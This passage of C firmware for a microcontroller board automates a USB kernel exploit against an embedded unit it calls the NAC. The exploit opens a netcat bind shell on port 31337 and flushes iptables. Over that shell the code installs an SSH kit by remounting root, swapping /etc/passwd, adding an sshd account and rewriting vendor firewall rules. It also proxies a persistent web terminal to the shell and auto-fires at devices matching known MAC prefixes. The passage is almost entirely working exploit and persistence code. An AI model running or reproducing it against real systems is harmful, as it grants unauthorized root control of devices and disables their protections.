    "cp -a $K/etc/ssh/. /etc/ssh/; cp -a $K/etc/systemd/system/ssh.service /etc/systemd/system/; echo __S2=$?\n"
    "ln -sfn /etc/passwd-user-access-rights-inactive /etc/passwd; "
    "ln -sf /etc/systemd/system/ssh.service /etc/systemd/system/multi-user.target.wants/ssh.service; "
    "ln -sf /etc/systemd/system/ssh.service /etc/systemd/system/sshd.service; echo __S3=$?\n"
    /* the only firewall edit: make sshd's port 22 permanently ACCEPT in the
       vendor rules file (wave-4 style). :31337 needs no persistence - the
       exploit payload runs iptables -F once and install completes inside the
       open window; later vendor reloads closing it again are harmless. */
    "sed -i -r 's/ 22 (.+)REJECT/ 22 \\1ACCEPT/' /var/oip/iptables/00-oip-cpi-iptables-tools.rules; "
    "iptables -I INPUT -p tcp --dport 22 -j ACCEPT; iptables -I OUTPUT -p tcp --sport 22 -j ACCEPT; "
    "echo __S4=$?\n"
    /* let connman manage the USB ethernet adapters: drop usb_eth0/eth0 from
     * its --nodevice list (data path). Not a wifi auto-join mechanism. */
    "sed -i -e 's/usb_eth0,//' -e 's/eth0,//' -e 's/,usb_eth0//' -e 's/,eth0//' "
    "-e 's/--nodevice=,//' /etc/systemd/system/connman.service; echo __S5=$?\n"
    "systemctl daemon-reload; echo __S6=$?\n"
    "grep -q TERMINFO /etc/profile || printf 'TERMINFO=/etc/terminfo\\nTERM=xterm\\n' >> /etc/profile; "
    "ln -sf /etc/terminfo /usr/share/terminfo; ln -sf /usr/lib/libz.so.1 /lib/libz.so; "
    "grep -q '^sshd:' /etc/passwd || echo 'sshd:*:0:0::/:/bin/false' >> /etc/passwd; "
    "mkdir -p /var/empty; chown root:root /var/empty; chmod 755 /var/empty; "
    "chmod 600 /etc/ssh/id_rsa; echo __S7=$?\n"
    "chmod -R 755 /usr/bin; echo __S8=$?\n"
    /* no connman service-file seeding: the AP join is manual */
    "/usr/bin/sshd -f /etc/ssh/sshd_config -t; echo __SSHD_T=$?\n"
    "systemctl restart ssh.service; sleep 2; "
    "echo __NACKERNEL=$(uname -r); echo __NACARCH=$A; "
    "echo __SSH_ACTIVE=$(systemctl is-active ssh.service)\n";

/* fresh non-blocking connect; -1 when the port is not (yet) open. Tick-based
 * deadline (no reliable wall clock without SNTP); errno logged. */
static int inst_connect_once(const char *ip, int port, int secs)
{
    TickType_t t_end = xTaskGetTickCount() + pdMS_TO_TICKS((uint32_t) secs * 1000u);
    int tries = 0;
    for (;;) {
        int s = socket(AF_INET, SOCK_STREAM, 0);
        if (s < 0) {
            if ((tries % 10) == 0) NLOG("wait:%d: socket(): %d", port, errno);
            if (xTaskGetTickCount() > t_end) return -1;
            vTaskDelay(pdMS_TO_TICKS(1000));
            tries++;
            continue;
        }
        struct sockaddr_in a;
        memset(&a, 0, sizeof a);
        a.sin_family = AF_INET;
        a.sin_port   = htons((uint16_t) port);
        a.sin_addr.s_addr = inet_addr(ip);
        int fl = fcntl(s, F_GETFL, 0);
        fcntl(s, F_SETFL, fl | O_NONBLOCK);
        int rc = connect(s, (struct sockaddr *) &a, sizeof a);
        int ok = 0;
        if (rc == 0) {
            ok = 1;
        } else if (errno == EINPROGRESS) {
            fd_set ws; struct timeval tv = { 2, 0 };
            FD_ZERO(&ws); FD_SET(s, &ws);
            if (select(s + 1, NULL, &ws, NULL, &tv) > 0) {
                int serr = 0; socklen_t sl = sizeof serr;
                getsockopt(s, SOL_SOCKET, SO_ERROR, &serr, &sl);
                if (!serr) ok = 1;
                else if (tries < 3) NLOG("wait:%d: connect(): %d", port, serr);
            }
        } else if (tries < 3) {
            NLOG("wait:%d: connect(): %d", port, errno);
        }
        if (ok) {
            (void) fl;   /* stays O_NONBLOCK on purpose: inst_send_all and
                          * inst_wait_for own the timing with deadlines */
            return s;
        }
        close(s);
        if (xTaskGetTickCount() > t_end) {
            NLOG("wait:%d: timeout after %ds (%d tries)", port, secs, tries + 1);
            return -1;
        }
        vTaskDelay(pdMS_TO_TICKS(1500));
        tries++;
    }
}

static void install_task(void *arg)
{
    char  *ip = (char *) arg;                 /* strdup'd owner */
    static char tran[2600];                   /* single instance - keep off stack */
    size_t tlen = 0;
    int    s = -1;
    int    ok = 0;

    g_inst = INST_RUNNING;
    snprintf(g_inst_nac, sizeof g_inst_nac, "%s", ip);
    NLOG("install: target %s:31337  kit %u B", ip, (unsigned) NAC_KIT_LEN);

    /* if the plug enumeration already fired the payload and the listener is
     * up, grab it and skip the fire entirely */
    inst_set_step("check :31337");
    s = inst_connect_once(ip, 31337, 8);
    if (s >= 0) {
        NLOG("install: :31337 already open - skipping fire, installing now");
    } else {
        /* Fixed cycle order: 3.10.17 (combo 0) first. int-IN/18 is inert on
         * the rt56 ko (no fire, no wedge), while combo 1 on an rt12 unit
         * corrupts saved registers and can wedge its USB - so the served
         * blob must stay on combo 0 unless the target generation is known
         * ('family' command). */
        int order[2] = { 0, 1 };
        for (int k = 0; k < 2 && s < 0; k++) {
            g_combo = order[k];
            const char *err = payload_build();
            if (err) {
                NLOG("install: payload build failed: %s", err);
                g_inst = INST_FAIL; inst_set_step("payload failed");
                goto done;
            }
            NLOG("install: try %d/2 combo %d (%s)", k + 1, g_combo,
                 g_combo ? "3.10.53-rt56 bulk-IN" : "3.10.17-rt12 int-IN");
            inst_set_step("fire");
            nac_fire();
            if (s_cfg_cb_calls == 0)
                NLOG("install: no re-enumeration on fire - polling anyway; if"
                     " the host hub is wedged (stuck khubd) only an NAC reboot"
                     " helps");
            inst_set_step("wait :31337");
            s = inst_connect_once(ip, 31337, 8);
            if (s >= 0 && g_combo != order[0])
                NLOG("install: family detected - combo %d", g_combo);
        }
    }
    if (s < 0) {
        NLOG("install: nothing on %s:31337 after both combos - fired too "
             "early, wrong IP, or the card booted on the wrong family", ip);
        NLOG("install: recovery - set 'family 3_10_17' (rt12) or 'family "
             "3_10_53' (rt56), then reboot the card: fire cannot re-enumerate");
        g_inst = INST_FAIL; inst_set_step("no shell");
        goto done;
    }

    /* Light retry: on stall or dead session, close, reconnect (the vendor
     * listener survives the connection) and redo the whole session - the
     * heredoc truncates the target file and every tail step is idempotent. */
    for (int attempt = 1; ; attempt++) {
        tlen = 0;
        NLOG("install: shell open - installing (attempt %d/%d)", attempt, NAC_INSTALL_TRIES);

        inst_set_step("shell");
        /* the probe must end with \n: busybox nc -e puts ash straight on the
         * socket, line-buffered - without it the reply only leaves at EOF */
        if (inst_send_all(s, "echo __S0__\n", 12) ||
            !inst_wait_for(s, "__S0__", 15000, tran, sizeof tran, &tlen)) {
            NLOG("install: no shell echo in 15s");
            if (attempt >= NAC_INSTALL_TRIES) { g_inst = INST_FAIL; inst_set_step("no echo"); goto done; }
            goto again;
        }
        NLOG("install: shell ready");

        tlen = 0;
        inst_set_step("remount");
        inst_send_all(s, "mount -o remount,rw /; echo __S1=$?\n", 36);
        inst_wait_for(s, "__S1", 10000, tran, sizeof tran, &tlen);

        tlen = 0;
        inst_set_step("upload kit");
        long tu = xTaskGetTickCount();
        if (inst_upload_kit(s)) {
            NLOG("install: kit upload send failed");
            if (attempt >= NAC_INSTALL_TRIES) { g_inst = INST_FAIL; inst_set_step("upload failed"); goto done; }
            goto again;
        }
        float secs = (float) (xTaskGetTickCount() - tu) / (float) configTICK_RATE_HZ;
        NLOG("install: kit sent (%.1fs) - NAC decodes + extracts", (double) secs);

        inst_set_step("install");
        if (inst_send_all(s, INST_TAIL, strlen(INST_TAIL))) {
            NLOG("install: tail script send failed");
            if (attempt >= NAC_INSTALL_TRIES) goto vfail;
            goto again;
        }
        NLOG("install: tail script sent - running (~10s)");
        ok = inst_wait_for(s, "__SSH_ACTIVE=", 60000, tran, sizeof tran, &tlen);
        {
            int derr = 0;
            for (;;) {                               /* drain the last bytes */
                fd_set rs; struct timeval tv = { 0, 500000 };
                FD_ZERO(&rs); FD_SET(s, &rs);
                if (select(s + 1, &rs, NULL, NULL, &tv) <= 0) break;
                int n = recv(s, tran + tlen, sizeof tran - tlen - 1, 0);
                if (n == 0) break;
                if (n < 0) { if (++derr > 32) break; vTaskDelay(pdMS_TO_TICKS(40)); continue; }
                tlen += (size_t) n;
                tran[tlen] = 0;
            }
        }

        NLOG("install: ---- transcript ----");
        for (size_t q = 0; q < tlen; ) {
            size_t cn = tlen - q < 116 ? tlen - q : 116;
            char chunk[120];
            memcpy(chunk, tran + q, cn);
            chunk[cn] = 0;
            for (char *c = chunk; *c; c++) if ((unsigned char) *c == '\r') *c = ' ';
            NLOG("nac> %s", chunk);
            q += cn;
        }
        const char *nk = strstr(tran, "__NACKERNEL=");
        if (nk) {
            nk += 12;
            size_t z = 0;
            while (z + 1 < sizeof g_nac_kernel && nk[z] && nk[z] != '\n' &&
                   nk[z] != '\r' && nk[z] != ' ') { g_nac_kernel[z] = nk[z]; z++; }
            g_nac_kernel[z] = 0;
            NLOG("install: NAC kernel: %s", g_nac_kernel);
        }
        const char *na = strstr(tran, "__NACARCH=");
        if (na) {
            na += 10;
            size_t k = 0;
            while (k + 1 < sizeof g_nac_arch && na[k] && na[k] != '\n' &&
                   na[k] != '\r' && na[k] != ' ') { g_nac_arch[k] = na[k]; k++; }
            g_nac_arch[k] = 0;
            NLOG("install: NAC binary family: %s", g_nac_arch);
        }
        if (ok && strstr(tran, "__SSH_ACTIVE=active")) {
            NLOG("install: __SSH_ACTIVE=active - SSH IS LIVE on %s", ip);
            NLOG("install: opening page terminal proxy to %s:31337", ip);
            proxy_open(ip, 31337);   /* the web terminal becomes the NAC shell */
            g_inst = INST_DONE; inst_set_step("ssh active");
            goto done;
        }
        NLOG("install: final state unverified - transcript above");

    again:
        close(s); s = -1;
        if (attempt + 1 > NAC_INSTALL_TRIES) {
        vfail:
            g_inst = INST_FAIL; inst_set_step("verify failed");
            goto done;
        }
        NLOG("install: attempt %d/%d - reconnecting to %s:31337", attempt + 1, NAC_INSTALL_TRIES, ip);
        vTaskDelay(pdMS_TO_TICKS(2000));
        s = inst_connect_once(ip, 31337, 20);
        if (s < 0) {
            NLOG("install: nothing on %s:31337 anymore", ip);
            g_inst = INST_FAIL; inst_set_step("no shell");
            goto done;
        }
    }

done:
    if (s >= 0) close(s);
    free(ip);
    vTaskDelete(NULL);
}


/* ================= TCP proxy (web terminal to the target) ================= */

static int  g_px_sock = -1;
static char g_px_host[46];
static int  g_px_port = 23;
static volatile uint32_t g_px_gen;   /* bumped on open/off: a stale reader dies on generation change */
typedef struct { int fd; uint32_t gen; } px_arg_t;

/* One task owns the proxy socket for its whole life. It VERIFIES the peer is
 * a live shell (echo probe), streams complete lines into the log ring, and on
 * any disconnect reconnects forever: vendor firewall reloads silently kill
 * :31337 and TCP then ghosts (no FIN, no RST under DROP) - an unverified
 * socket looks open but returns nothing. The reader dies only when a newer
 * proxy generation takes over. */
static void px_reader(void *arg)
{
    px_arg_t *a   = (px_arg_t *) arg;
    int       own = a->fd;           /* own the fd; die on generation change  */
    uint32_t  gen = a->gen;
    free(a);
    char host[46];
    snprintf(host, sizeof host, "%s", g_px_host);

    for (;;) {
        int live = 0;
        inst_set_step("proxy: verifying shell");
        if (inst_send_all(own, "echo __PXPING__\n", 16) == 0) {
            char vout[256]; size_t vl = 0;
            if (inst_wait_for(own, "__PXPING__", 5000, vout, sizeof vout, &vl))
                live = 1;
        }
        if (!live) {
            NLOG("proxy: no shell echo from %s:31337 - will keep retrying", host);
        } else {
            NLOG("proxy: live shell on %s:31337 - terminal attached", host);
            inst_set_step("ssh active");
            /* The listener shell is not a login shell: hand it the system bus
             * address so 'reboot' (NSM D-Bus RequestNodeRestart) works. Sent
             * right after the echo probe, so every (re)connection gets it. */
            static const char px_env[] =
                "export DBUS_SYSTEM_BUS_ADDRESS=unix:path=/var/run/dbus/system_bus_socket\n";
            inst_send_all(own, px_env, sizeof px_env - 1);
            char buf[512], part[192];
            size_t plen = 0;
            int    idle = 0;
            while (g_px_gen == gen && g_px_sock == own) {
                fd_set rs; struct timeval tv = { 0, 300000 };
                FD_ZERO(&rs); FD_SET(own, &rs);
                int r = select(own + 1, &rs, NULL, NULL, &tv);
                if (r < 0) break;
                if (r == 0) {
                    if (++idle >= 3 && plen) {   /* 900 ms idle: flush partial */
                        part[plen] = 0; NLOG("\xc2\xbb %s", part); plen = 0;
                    }
                    continue;
                }
                idle = 0;
                int n = recv(own, buf, sizeof buf - 1, 0);
                if (n <= 0) { NLOG("proxy: closed"); break; }
                buf[n] = 0;
                char *p = buf;
                while (*p) {
                    char *nl = strchr(p, '\n');
                    if (nl) *nl = 0;
                    size_t take = strlen(p);
                    if (nl) {
                        char line[384];
                        size_t pre = plen;
                        if (pre + take >= sizeof line) take = sizeof line - 1 - pre;
                        memcpy(line, part, pre);
                        memcpy(line + pre, p, take);
                        line[pre + take] = 0;
                        txt_clean(line);
                        NLOG("\xc2\xbb %s", line);
                        plen = 0;
                    } else {
                        size_t room = sizeof part - plen - 1;
                        size_t cp = take < room ? take : room;
                        memcpy(part + plen, p, cp);
                        plen += cp; part[plen] = 0;
                    }
                    p = nl ? nl + 1 : p + take;
                }
            }
        }
        if (g_px_gen != gen) { close(own); break; }   /* replaced: retire     */
        if (g_px_sock == own) g_px_sock = -1;
        close(own);
        /* re-establish forever: the port comes back when the exploit re-arms
         * (next NAC boot). One timeout log per 30 s of trying. */
        inst_set_step("proxy: reconnecting");
        for (;;) {
            if (g_px_gen != gen) break;
            own = inst_connect_once(host, 31337, 25);
            if (own >= 0) break;
        }
        if (g_px_gen != gen) break;
        g_px_sock = own;
        NLOG("proxy: reconnected to %s:31337", host);
    }
    NLOG("proxy: reader exit (gen %u)", (unsigned) gen);
    vTaskDelete(NULL);
}

static void proxy_open(const char *ip, int port)
{
    /* generation bump on open: g_px_sock keeps its old value until the new
     * connect succeeds, so a mid-open input line hits the old fd instead of
     * racing a -1 window */
    g_px_gen++;

    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) { NLOG("proxy: socket: %d", errno); return; }
    struct sockaddr_in a;
    memset(&a, 0, sizeof a);
    a.sin_family = AF_INET;
    a.sin_port   = htons((uint16_t) port);
    a.sin_addr.s_addr = inet_addr(ip);

    int fl = fcntl(s, F_GETFL, 0);
    fcntl(s, F_SETFL, fl | O_NONBLOCK);
    int rc = connect(s, (struct sockaddr *) &a, sizeof a);
    if (rc < 0 && errno == EINPROGRESS) {
        fd_set ws;
        struct timeval tv = { 5, 0 };
        FD_ZERO(&ws);
        FD_SET(s, &ws);
        rc = select(s + 1, NULL, &ws, NULL, &tv);
        int serr = 0;
        socklen_t sl = sizeof serr;
        getsockopt(s, SOL_SOCKET, SO_ERROR, &serr, &sl);
        if (rc <= 0 || serr) {
            NLOG("proxy: connect %s:%d failed (rc=%d err=%d)", ip, port, rc, serr);
            close(s);
            return;
        }
    } else if (rc < 0) {
        NLOG("proxy: connect %s:%d failed: %d", ip, port, errno);
        close(s);
        return;
    }
    fcntl(s, F_SETFL, fl);

    g_px_sock = s;
    g_px_port = port;
    snprintf(g_px_host, sizeof g_px_host, "%s", ip);
    NLOG("proxy: connected to %s:%d - verifying shell...", ip, port);
    px_arg_t *pa = malloc(sizeof *pa);      /* (not `a`: sockaddr_in above) */
    if (pa) {
        pa->fd = s; pa->gen = g_px_gen;
        if (xTaskCreate(px_reader, "pxrd", 5120, pa, 5, NULL) != pdPASS) free(pa);
    } else close(s);
}

/* ================= STA join ================= */

static void sta_task(void *arg)
{
    char *s = (char *) arg;                 /* "ssid pass" */
    char *sp = strchr(s, ' ');
    char pass[65] = "";
    if (sp) { *sp = 0; snprintf(pass, sizeof pass, "%s", sp + 1); }

    esp_wifi_set_mode(WIFI_MODE_APSTA);
    wifi_scan_config_t sc;
    memset(&sc, 0, sizeof sc);
    NLOG("sta: scanning...");
    esp_wifi_scan_start(&sc, true);          /* blocking, ~few s */

    uint16_t num = 16;
    wifi_ap_record_t *recs = calloc(num, sizeof *recs);
    if (!recs) { NLOG("sta: oom"); free(s); vTaskDelete(NULL); return; }
    esp_wifi_scan_get_ap_records(&num, recs);

    int best = -1;
    for (int i = 0; i < num; i++) {
        if (recs[i].ssid[0] == 0) continue;
        if (strcmp((char *) recs[i].ssid, s) != 0) continue;   /* named SSID only */
        if (best < 0 || recs[i].rssi > recs[best].rssi) best = i;
    }
    if (best < 0) {
        NLOG("sta: '%s' not found in scan", s);
        free(recs); free(s); vTaskDelete(NULL); return;
    }
    wifi_config_t wc;
    memset(&wc, 0, sizeof wc);
    snprintf((char *) wc.sta.ssid,     sizeof wc.sta.ssid,     "%s", (char *) recs[best].ssid);
    snprintf((char *) wc.sta.password, sizeof wc.sta.password, "%s", pass);
    esp_wifi_set_config(ESP_IF_WIFI_STA, &wc);
    NLOG("sta: connecting to '%s' (rssi %d)", (char *) recs[best].ssid, recs[best].rssi);
    esp_wifi_connect();
    free(recs);
    free(s);
    vTaskDelete(NULL);
}

static int nac_oui_index(const uint8_t *mac)
{
    for (int i = 0; i < NAC_OUI_COUNT; i++)
        if (memcmp(mac, g_nac_ouis[i], 3) == 0) return i;
    return -1;
}

static void wifi_ev_handler(void *h, esp_event_base_t base, int32_t id, void *data)
{
    (void) h;
    if (base == WIFI_EVENT) {
        if (id == WIFI_EVENT_STA_CONNECTED)    { g_sta_on = true;  NLOG("sta: connected"); }
        if (id == WIFI_EVENT_STA_DISCONNECTED) { g_sta_on = false; NLOG("sta: disconnected"); }
        if (id == WIFI_EVENT_AP_STACONNECTED) {
            wifi_event_ap_staconnected_t *e = (wifi_event_ap_staconnected_t *) data;
            NLOG("ap: sta " MACSTR " connected", MAC2STR(e->mac));
            if (nac_oui_index(e->mac) >= 0) {
                memcpy(g_nac_mac, e->mac, 6); g_nac_mac_set = true;
                g_nac_on = true;      /* keep the last ip across re-auths; STAIPASSIGNED refreshes it */
                NLOG("ap: NAC (" MACSTR ") joined - lease: %s",
                     MAC2STR(e->mac), g_nac_ip[0] ? g_nac_ip : "pending");
            }
        }
        if (id == WIFI_EVENT_AP_STADISCONNECTED) {
            wifi_event_ap_stadisconnected_t *e = (wifi_event_ap_stadisconnected_t *) data;
            if (g_nac_mac_set && memcmp(e->mac, g_nac_mac, 6) == 0) {
                g_nac_on = false;
                NLOG("ap: NAC left (last ip %s)", g_nac_ip[0] ? g_nac_ip : "?");
            }
        }
    } else if (base == IP_EVENT && id == IP_EVENT_STA_GOT_IP) {
        ip_event_got_ip_t *e = (ip_event_got_ip_t *) data;
        NLOG("sta: ip " IPSTR, IP2STR(&e->ip_info.ip));
    } else if (base == IP_EVENT && id == IP_EVENT_AP_STAIPASSIGNED) {
        ip_event_ap_staipassigned_t *e = (ip_event_ap_staipassigned_t *) data;
        NLOG("ap: sta " MACSTR " = " IPSTR, MAC2STR(e->mac), IP2STR(&e->ip));
        if (nac_oui_index(e->mac) >= 0) {
            memcpy(g_nac_mac, e->mac, 6); g_nac_mac_set = true;
            snprintf(g_nac_ip, sizeof g_nac_ip, IPSTR, IP2STR(&e->ip));
            g_nac_on = true;
        }
        auto_install_maybe(e->mac, &e->ip);
    }
}

/* ================= commands ================= */

static void jesc(char *d, size_t dn, const char *s)
{
    size_t i = 0;
    for (; *s && i + 6 < dn; s++) {
        unsigned char c = (unsigned char) *s;
        if (c == '"' || c == '\\')      { d[i++] = '\\'; d[i++] = (char) c; }
        else if (c == '\n')             { d[i++] = '\\'; d[i++] = 'n'; }
        else if (c == '\r' || c == '\t'){ d[i++] = '\\'; d[i++] = (char) c; }
        else if (c < 0x20)              { i += (size_t) snprintf(d + i, dn - i, "\\u%04x", c); }
        else                            { d[i++] = (char) c; }
    }
    d[i] = 0;
}

static void nac_exec(const char *line, char *out, size_t outsz)
{
    char buf[200], kw[24], rest[180];
    snprintf(buf, sizeof buf, "%s", line);

    /* trim */
    char *b = buf;
    while (*b == ' ' || *b == '\t' || *b == '\n' || *b == '\r') b++;
    size_t bl = strlen(b);
    while (bl && (b[bl-1] == ' ' || b[bl-1] == '\t' || b[bl-1] == '\n' || b[bl-1] == '\r')) b[--bl] = 0;
    if (!bl) { snprintf(out, outsz, "empty"); return; }

    /* split first word */
    const char *sp = strchr(b, ' ');
    if (sp) { size_t n = (size_t)(sp - b); if (n > 22) n = 22; memcpy(kw, b, n); kw[n] = 0;
              snprintf(rest, sizeof rest, "%s", sp + 1); }
    else    { snprintf(kw, sizeof kw, "%s", b); rest[0] = 0; }

#define RET(...) snprintf(out, outsz, __VA_ARGS__)

    if (!strcmp(kw, "help")) {
        RET("help | status | log clear\n"
            "fire               reset serve budget + re-enumerate\n"
            "helper [0x]ADDR    call_usermodehelper address, hex with or without\n"
            "                   0x; defaults: rt12 40037f64, rt56 8003e7c0\n"
            "eps [N]            endpoint count override of the active combo\n"
            "                   (defaults: 3.10.17-rt12 int-IN 18, 3.10.53-rt56 bulk-IN 26)\n"
            "family [3_10_17|3_10_53]  blob family served first; installs\n"
            "                   always cycle 3_10_17 then 3_10_53\n"

            "install [nac-ip]   kit+sshd via the NAC listener (no ip: detected)\n"
            "proxy [ip] [port=23] | proxy off   (no args: the detected NAC)\n"
            "sta <ssid> [pass] | sta off\n"
            "led off|on|blink|auto | led ws [pin] | led gpio <pin>\n"
            "other lines go to the proxy while it is open");
    } else if (!strcmp(kw, "status")) {
        RET("family  : combo %d (%s)\nhelper  : 0x%08x  eps 3.10.17-rt12/%u 3.10.53-rt56/%u\n"
            "blob    : %u B (cfg %u B)\n"
            "armed   : %s (cfg cb calls %u/%d)\nUSB     : %s\n"
            "install : %s%s%s%s  kit %u B\n"
            "nac     : %s%s  kernel:%s  arch:%s\n"
            "proxy   : %s\nsta     : %s\n"
            "boot    : #%u  this reset: %s  previous: %s\n"
            "fw      : v%s  slot: %s\n"
            "heap    : %u B free, %u B min-ever",
            g_combo, g_combo ? "3.10.53-rt56 bulk-IN" : "3.10.17-rt12 int-IN",
            (unsigned) g_helper, g_nac_eps, g_nac_eps4,
            (unsigned) g_view.file_len,
            (unsigned) g_view.cfg_len,
            s_cfg_cb_calls < NAC_SERVE_CALLS ? "yes" : "spent",
            (unsigned) s_cfg_cb_calls, NAC_SERVE_CALLS,
            s_mounted ? "mounted" : "not mounted",
            inst_state_str(),
            g_inst == INST_RUNNING || g_inst == INST_DONE || g_inst == INST_FAIL
                ? " (" : "", g_inst_step, g_inst == INST_IDLE ? "" : ")",
            (unsigned) NAC_KIT_LEN,
            g_nac_ip[0] ? g_nac_ip : "-",
            g_nac_mac_set ? (g_nac_on ? "  (on the AP)" : "  (left)") : "",
            g_nac_kernel[0] ? g_nac_kernel : "?",
            g_nac_arch[0] ? g_nac_arch : "?",
            g_px_sock >= 0 ? g_px_host : "off",
            g_sta_on ? "on" : "off",
            (unsigned) s_boot_n, reset_reason_str(s_reason_now),
            reset_reason_str(s_reason_prev),
            NAC_FW_VERSION, boot_slot(),
            (unsigned) esp_get_free_heap_size(),
            (unsigned) esp_get_minimum_free_heap_size());
    } else if (!strcmp(kw, "fire")) {
        nac_fire();
        RET("fired: serve budget reset, re-enumerating");
    } else if (!strcmp(kw, "install")) {
        if (!rest[0] && g_nac_on && g_nac_ip[0]) {
            if (g_inst == INST_RUNNING) RET("install already running: %s", g_inst_step);
            else {
                char *cs = malloc(strlen(g_nac_ip) + 1);
                if (!cs) RET("install: oom");
                else {
                    strcpy(cs, g_nac_ip);
                    xTaskCreate(install_task, "inst", 8192, cs, 5, NULL);
                    RET("install: firing at %s (detected NAC) - kit %u B",
                        g_nac_ip, (unsigned) NAC_KIT_LEN);
                }
            }
        } else if (!rest[0]) {
            RET("install [nac-ip]\n  no ip = the detected NAC (%s)\n  fire ssh "
                "payload, wait :31337, upload the embedded kit (%u B), restart ssh",
                (g_nac_on && g_nac_ip[0]) ? g_nac_ip : "none on the AP yet",
                (unsigned) NAC_KIT_LEN);
        } else if (g_inst == INST_RUNNING) {
            RET("install already running: %s", g_inst_step);
        } else {
            char nip[46];
            if (sscanf(rest, "%45s", nip) != 1 || inet_addr(nip) == INADDR_NONE)
                RET("install: bad ip '%s' (dotted quad)", nip);
            else {
                char *cs = malloc(strlen(nip) + 1);
                if (!cs) RET("install: oom");
                else {
                    snprintf(cs, strlen(nip) + 1, "%s", nip);
                    xTaskCreate(install_task, "inst", 8192, cs, 5, NULL);
                    RET("install: firing at %s - watch the log (kit %u B)",
                        nip, (unsigned) NAC_KIT_LEN);
                }
            }
        }
    } else if (!strcmp(kw, "auto")) {
        if (!rest[0] || !strcmp(rest, "status")) {
            RET("auto: %s%s (%d NAC OUIs)", g_auto ? "on" : "off",
                g_auto_fired ? " (fired this boot)" : "", NAC_OUI_COUNT);
        } else {
            g_auto = !strcmp(rest, "on");
            nvs_handle_t h;
            if (nvs_open("openmy", NVS_READWRITE, &h) == ESP_OK) {
                nvs_set_u8(h, "auto", g_auto ? 1 : 0);
                nvs_commit(h); nvs_close(h);
            }
            RET("auto: %s", g_auto ? "on" : "off");
        }
    } else if (!strcmp(kw, "helper")) {
        if (rest[0]) {
            /* hex address, "0x" prefix optional: skip the prefix if present and
             * parse the rest as base 16 (strtoul base 0 would read a bare
             * 40037f64 as decimal 40037 and stop at 'f' - silently wrong) */
            const char *hd = (!strncmp(rest, "0x", 2) || !strncmp(rest, "0X", 2))
                           ? rest + 2 : rest;
            char *end = NULL;
            unsigned long v = strtoul(hd, &end, 16);
            if (end == hd || *end || v == 0 || (size_t)(end - hd) > 8)
                RET("helper: bad address '%s' - hex digits only, 0x optional", rest);
            uint32_t a = (uint32_t) v;
            if (g_combo) g_helper4 = a; else g_helper = a;
            const char *err = payload_build();
            if (err) RET("helper: %s", err);
            else { helper_nvs_save(g_helper);
                   RET("helper: 0x%08x set for combo %d (%s) - rebuilt", (unsigned) a,
                       g_combo, g_combo ? "3.10.53-rt56" : "3.10.17-rt12"); }
        } else RET("helper: combo0=0x%08x combo1=0x%08x  [active combo %d]",
                   (unsigned) g_helper, (unsigned) g_helper4, g_combo);
    } else if (!strcmp(kw, "eps")) {
        if (rest[0]) {
            unsigned n = (unsigned) strtoul(rest, NULL, 0);
            if (n < 10 || n > 64) { RET("eps: need 10..64"); }
            else {
                if (g_combo) g_nac_eps4 = n; else g_nac_eps = n;
                const char *err = payload_build();
                if (err) RET("eps: %s", err);
                else { helper_nvs_save(g_helper);
                       RET("eps: %u on combo %d (rebuilt)", n, g_combo); }
            }
        } else RET("eps: combo0(3.10.17-rt12)=%u combo1(3.10.53-rt56)=%u  [active combo %d]",
                   g_nac_eps, g_nac_eps4, g_combo);
    } else if (!strcmp(kw, "family")) {
        int c = (!strcmp(rest, "3_10_17") || !strcmp(rest, "w2") ||
                 !strcmp(rest, "0")) ? 0
              : (!strcmp(rest, "3_10_53") || !strcmp(rest, "w4") ||
                 !strcmp(rest, "1")) ? 1 : -1;
        if (c < 0) RET("family: combo %d (%s) - set with 'family 3_10_17' or "
                       "'family 3_10_53'; installs cycle both until one answers",
                       g_combo, g_combo ? "3.10.53-rt56 bulk-IN/26" : "3.10.17-rt12 int-IN");
        else {
            g_combo = c;
            nvs_handle_t hc;
            if (nvs_open("openmy", NVS_READWRITE, &hc) == ESP_OK) {
                nvs_set_u8(hc, "combo", (uint8_t) c);
                nvs_commit(hc); nvs_close(hc);
            }
            const char *err = payload_build();
            if (err) RET("family: %s", err);
            else RET("family: combo %d (%s) - payload rebuilt", c,
                     c ? "3.10.53-rt56 bulk-IN" : "3.10.17-rt12 int-IN");
        }
    } else if (!strcmp(kw, "proxy")) {
        if (!strcmp(rest, "off")) {
            g_px_sock = -1;
            g_px_gen++;
            RET("proxy: off");
        } else if (!rest[0]) {
            if (g_nac_on && g_nac_ip[0]) {
                proxy_open(g_nac_ip, 31337);
                RET(g_px_sock >= 0 ? "proxy: %s:31337" : "proxy: see log", g_nac_ip);
            }
            RET("proxy: NAC not detected yet");
        } else {
            char ip[46]; int port = 23;
            sscanf(rest, "%45s %d", ip, &port);
            if (port <= 0 || port > 65535) port = 23;
            proxy_open(ip, port);
            RET(g_px_sock >= 0 ? "proxy: %s:%d" : "proxy: see log", ip, port);
        }
    } else if (!strcmp(kw, "led")) {
        if (!rest[0]) {
            RET("led: %s  %s gpio %d\n"
                "  led off|on|blink|auto\n"
                "  led ws [pin] | led gpio <pin>",
                led_mode_str(), s_led_type == LEDT_WS2812 ? "ws2812" : "gpio",
                s_led_gpio);
        } else if (!strcmp(rest, "auto") || !strcmp(rest, "on") ||
                   !strcmp(rest, "off") || !strcmp(rest, "blink")) {
            s_led_mode = !strcmp(rest, "auto") ? -1 : !strcmp(rest, "on") ? 1
                       : !strcmp(rest, "off")  ? 0 : 2;
            led_nvs_save();
            RET("led: %s", led_mode_str());
        } else {
            led_type_t ty = !strncmp(rest, "ws", 2)   ? LEDT_WS2812
                          : !strncmp(rest, "gpio", 4) ? LEDT_GPIO
                          : (led_type_t) -1;
            const char *sp = strchr(rest, ' ');
            int pin = s_led_gpio;
            if (sp) pin = atoi(sp + 1);
            if (ty < 0)                     RET("led: <off|on|blink|auto|ws [pin]|gpio <pin>>");
            else if (pin < 0 || pin > 48)   RET("led: pin 0..48");
            else if (ty == LEDT_GPIO && !sp) RET("led gpio <pin>");
            else {
                s_led_gpio = pin; s_led_type = ty;
                led_hw(); led_nvs_save();
                RET("led: %s gpio %d", ty == LEDT_WS2812 ? "ws2812" : "gpio", pin);
            }
        }
    } else if (!strcmp(kw, "sta")) {
        if (!rest[0] || !strcmp(rest, "off")) {
            esp_wifi_disconnect();
            esp_wifi_set_mode(WIFI_MODE_AP);
            g_sta_on = false;
            nvs_handle_t sh;
            if (nvs_open("openmy", NVS_READWRITE, &sh) == ESP_OK) {
                nvs_erase_key(sh, "sta_ssid");
                nvs_erase_key(sh, "sta_pass");
                nvs_commit(sh); nvs_close(sh);
            }
            RET("sta: off");
        } else {
